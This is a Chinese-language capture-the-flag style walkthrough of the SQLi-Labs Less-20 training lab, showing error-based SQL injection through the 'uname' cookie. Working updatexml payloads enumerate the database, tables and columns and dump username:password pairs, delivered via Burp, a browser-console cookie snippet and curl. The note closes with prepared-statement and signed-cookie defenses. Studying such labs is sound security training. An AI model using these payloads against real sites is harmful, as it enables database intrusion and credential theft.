# SQLi-Labs Less-20 Cookie 注入 通关笔记

> L18/L19 打的是你"发出去"的头。
>
> **L20 打的是你"带回来"的东西——Cookie。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLI-Labs |
| 关卡 | Less-20 (Cookie Injection - Error Based - string) |
| 地址 | `http://localhost/sqli-labs/Less-20/` |
| 注入点 | **Cookie 里的 `uname`** |
| 方法 | 报错注入 |

---

## 二、后台代码

### 2.1 登录时

```php
if(isset($_POST['uname']) && isset($_POST['passwd'])){
    // 正常校验
    ...
    setcookie('uname', $cookee, time()+3600);   // ← 把用户名写进 Cookie
}
```

### 2.2 带着 Cookie 访问时（注入点）

```php
if(!isset($_COOKIE['uname'])){ ...显示登录表单... }

$cookee = $_COOKIE['uname'];

echo "YOUR COOKIE : uname = $cookee ...";

$sql = "SELECT * FROM users WHERE username='$cookee' LIMIT 0,1";
$result = mysqli_query($con1, $sql);

if(!$result){
    die('Issue with your mysql: ' . mysqli_error($con1));   // ← 报错会打印
}
```

**关键：`$cookee` 被直接拼进 `username='$cookee'`。**

---

## 三、我的解题步骤

### 步骤 1：先正常登录，拿到 Cookie

**`admin` / `admin` 登录后，浏览器会存一个 Cookie：**

```
uname=admin
```

### 步骤 2：改 Cookie 为 payload

**把 Cookie 改成：**

```
uname=1' and updatexml(1,concat(0x7e,database()),1) #
```

**实测返回：**

```
Issue with your mysql: XPATH syntax error: '~security~'
```

### 步骤 3：为什么用 `#` 不用 `-- `

**这是这关最大的坑。**

**我第一次用 `-- ` 失败了：**

```
Issue with your mysql: ... near '' LIMIT 0,1' at line 1
```

**原因：HTTP 头的值会忽略结尾空格。**

```
Cookie: uname=1' and updatexml(...) --      ← 结尾空格被吃掉
                                   ↑
                              变成 "--"，不是注释
```

**改用 `#`（不需要空格）就成功了。**

**或者用 `and '1'='1` 收尾（不用注释）：**

```
uname=1' and updatexml(1,concat(0x7e,database()),1) and '1'='1
```

**实测也成功。**

### 步骤 4：爆表名

```
uname=1' and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1) #
```

**实测：**

```
'~emails,referers,uagents,users~'
```

### 步骤 5：爆字段

```
uname=1' and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1) #
```

**实测：**

```
'~id,username,password~'
```

### 步骤 6：爆数据

```
uname=1' and updatexml(1,concat(0x7e,
(select concat(username,0x3a,password) from users limit 0,1),0x7e),1) #
```

**实测：**

```
'~Dumb:Dumb~'
```

---

## 四、原理分析

### 4.1 Cookie 和请求头的关系

```
Cookie 是 HTTP 请求头的一部分：

GET /Less-20/ HTTP/1.1
Host: localhost
Cookie: uname=1' and updatexml(...) #
```

**所以 Cookie 注入本质上是"请求头注入"的一种。**

### 4.2 为什么这里是 SELECT

**L18/L19 是 INSERT，L20 是 SELECT：**

```sql
SELECT * FROM users WHERE username='$cookee' LIMIT 0,1
```

**所以这关理论上也能用 union 取数据——但报错注入更省事。**

### 4.3 为什么 `#` 能注释、`-- ` 不行

| 注释符 | 要求 |
| --- | --- |
| `-- ` | **后面必须有空白字符** |
| `#` | 不需要 |

**HTTP 头去掉了结尾空格，`-- ` 就退化成 `--`，不是注释了。**

**这是 Header 注入的通用坑。**

---

## 五、抓包怎么做

### Burp

**登录后，在后续请求里找到 `Cookie:` 行，改成 payload。**

### Console

```js
document.cookie = "uname=" + encodeURIComponent("1' and updatexml(1,concat(0x7e,database()),1) #");
location.reload();
```

**注意用 `encodeURIComponent`，否则特殊字符会被浏览器拒绝。**

### curl

```bash
curl -s "http://localhost/sqli-labs/Less-20/" \
  -H "Cookie: uname=1' and updatexml(1,concat(0x7e,database()),1) #"
```

**不需要 POST，直接 GET 就行。**

---

## 六、L18 / L19 / L20 对比

| | L18 | L19 | **L20** |
| --- | --- | --- | --- |
| 位置 | User-Agent | Referer | **Cookie** |
| 语句 | INSERT | INSERT | **SELECT** |
| 前提 | 登录成功 | 登录成功 | **先登录拿 Cookie** |
| 注释符 | `and '1'='1'` | `and '1'='1'` | **`#`** |
| 报错输出 | ✅ | ✅ | ✅（`die()` 里） |

### 6.1 三关的共同点

**都是"非 URL/POST 参数"的注入点。**

| 位置 | 你以为 | 实际 |
| --- | --- | --- |
| User-Agent | 浏览器自动的 | **可改** |
| Referer | 浏览器自动的 | **可改** |
| Cookie | 服务器给的 | **可改** |

---

## 七、踩坑

### 坑 1：用 `-- ` 注释

**Header 会吃掉结尾空格，注释失效。**

**用 `#` 或 `and '1'='1'`。**

### 坑 2：忘了先登录

**没有 Cookie，页面只显示登录表单。**

**得先 `admin`/`admin` 登录一次。**

### 坑 3：Cookie 里放特殊字符被浏览器拦

**用 `encodeURIComponent` 或直接在 Burp 里改。**

### 坑 4：以为 Cookie 是"服务器存的，我改不了"

**Cookie 在客户端，随便改。**

**只是改完服务器可能不认——但注入点不在乎认不认。**

---

## 八、防御

### 8.1 预编译

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE username=? LIMIT 0,1");
$stmt->bind_param('s', $cookee);
$stmt->execute();
```

### 8.2 不要用 Cookie 存明文用户名

**更安全的做法：**

```php
// 存一个随机的 session id
setcookie('sid', bin2hex(random_bytes(16)), ...);

// 服务端查 session 表拿到用户
$user = get_user_by_session($_COOKIE['sid']);
```

**这样 Cookie 里没有可注入的内容。**

### 8.3 给 Cookie 加签名

```php
$value = $username . '.' . hash_hmac('sha256', $username, $secret);
```

**改了就验签失败。**

---

## 九、总结

| 要点 | 内容 |
| --- | --- |
| 注入点 | Cookie 的 `uname` |
| 语句 | `SELECT * FROM users WHERE username='$cookee'` |
| 坑 | **Header 会吃结尾空格，不能用 `-- `** |
| 替代 | `#` 或 `and '1'='1'` |
| 结果 | `~security~`、表名、字段、数据 |

**一句话**：

> **Cookie 也是请求头，也是用户可控的，也能注入。**
>
> **而且它有个坑：结尾空格会丢，`--` 注释在这里不管用。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [MDN: Cookie](https://developer.mozilla.org/zh-CN/docs/Web/HTTP/Cookies)
- [OWASP: SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
